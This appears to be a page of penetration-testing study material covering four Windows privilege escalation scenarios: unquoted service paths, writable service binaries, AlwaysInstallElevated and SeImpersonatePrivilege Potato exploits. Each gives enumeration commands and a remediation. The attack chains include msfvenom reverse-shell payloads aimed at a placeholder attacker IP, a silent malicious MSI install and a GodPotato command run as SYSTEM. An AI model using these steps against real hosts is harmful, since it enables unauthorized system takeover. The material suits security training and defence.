# Windows Privilege Escalation Scenarios (Scenarios 17–20)

**Difficulty**: Intermediate  
**Prerequisites**: [Windows PrivEsc](../07-privesc/03-windows-privesc.md), [Windows Fundamentals](../03-windows/01-windows-fundamentals.md)  
**Estimated Study Time**: 3 hours  

---

## Scenario 17: Unquoted Service Path Exploitation
* **Scenario Context**: Low-privileged access on Windows 10 workstation.
* **Reconnaissance & Identification**:
  ```cmd
  wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\"
  # Path: C:\Program Files\Custom App\Service Engine\engine.exe
  ```
* **Attack Chain**:
  1. Service path contains spaces and lacks quotation marks. Windows attempts to execute:
     * `C:\Program.exe`
     * `C:\Program Files\Custom.exe`
     * `C:\Program Files\Custom App\Service.exe`
  2. Verify write permissions on `C:\Program Files\Custom App`:
     ```cmd
     icacls "C:\Program Files\Custom App"
     # BUILTIN\Users:(OI)(CI)(W,WDAC)
     ```
  3. Generate payload as `Service.exe`:
     ```bash
     msfvenom -p windows/x64/shell_reverse_tcp LHOST=[ATTACKER_IP] LPORT=[ATTACKER_PORT] -f exe-service -o Service.exe
     ```
  4. Upload to `C:\Program Files\Custom App\Service.exe` and restart service: `sc stop CustomService && sc start CustomService`.
* **Remediation**: Enclose all service paths containing spaces in double quotes.

---

## Scenario 18: Insecure Service Binary Permissions (Modifiable Binary)
* **Scenario Context**: Enumerating service permissions with AccessChk.
* **Reconnaissance & Identification**:
  ```cmd
  accesschk.exe /accepteula -uwcqv Users "C:\Services\monitoring.exe"
  # RW BUILTIN\Users: FILE_ALL_ACCESS
  ```
* **Attack Chain**:
  1. Backup original binary: `copy C:\Services\monitoring.exe C:\Services\monitoring.bak`.
  2. Replace `monitoring.exe` with reverse shell executable.
  3. Restart service or reboot host -> Shell spawned under `NT AUTHORITY\SYSTEM`.
* **Remediation**: Remove write permissions for standard users from service directories.

---

## Scenario 19: AlwaysInstallElevated Policy Abuse
* **Scenario Context**: Registry audit reveals MSI elevated installation enabled.
* **Reconnaissance & Identification**:
  ```cmd
  reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
  reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
  # Both values are 0x1!
  ```
* **Attack Chain**:
  1. Generate malicious MSI package:
     ```bash
     msfvenom -p windows/x64/shell_reverse_tcp LHOST=[ATTACKER_IP] LPORT=[ATTACKER_PORT] -f msi -o installer.msi
     ```
  2. Execute installer quietly:
     ```cmd
     msiexec /quiet /qn /i installer.msi
     ```
  3. Shell received under SYSTEM context.
* **Remediation**: Set both `AlwaysInstallElevated` registry keys to `0` or delete them.

---

## Scenario 20: Token Impersonation (`SeImpersonatePrivilege` / Potato Exploit)
* **Scenario Context**: Shell landed under `iis apppool\defaultapppool` or `LOCAL SERVICE`.
* **Reconnaissance & Identification**:
  ```cmd
  whoami /priv
  # Privilege Name: SeImpersonatePrivilege - State: Enabled
  ```
* **Attack Chain**:
  1. Identify Windows OS build version (`systeminfo`).
  2. Select appropriate Potato exploit:
     * Windows Server 2016/2019: `SweetPotato.exe` or `GodPotato.exe`.
     * Windows 10/11 / Server 2022: `GodPotato-NET4.exe`.
  3. Execute command as SYSTEM:
     ```cmd
     GodPotato.exe -cmd "cmd.exe /c whoami"
     # Output: nt authority\system
     ```
  4. Spawn interactive SYSTEM shell back to Kali.
* **Remediation**: Restrict `SeImpersonatePrivilege` strictly to necessary service accounts; isolate IIS pools.
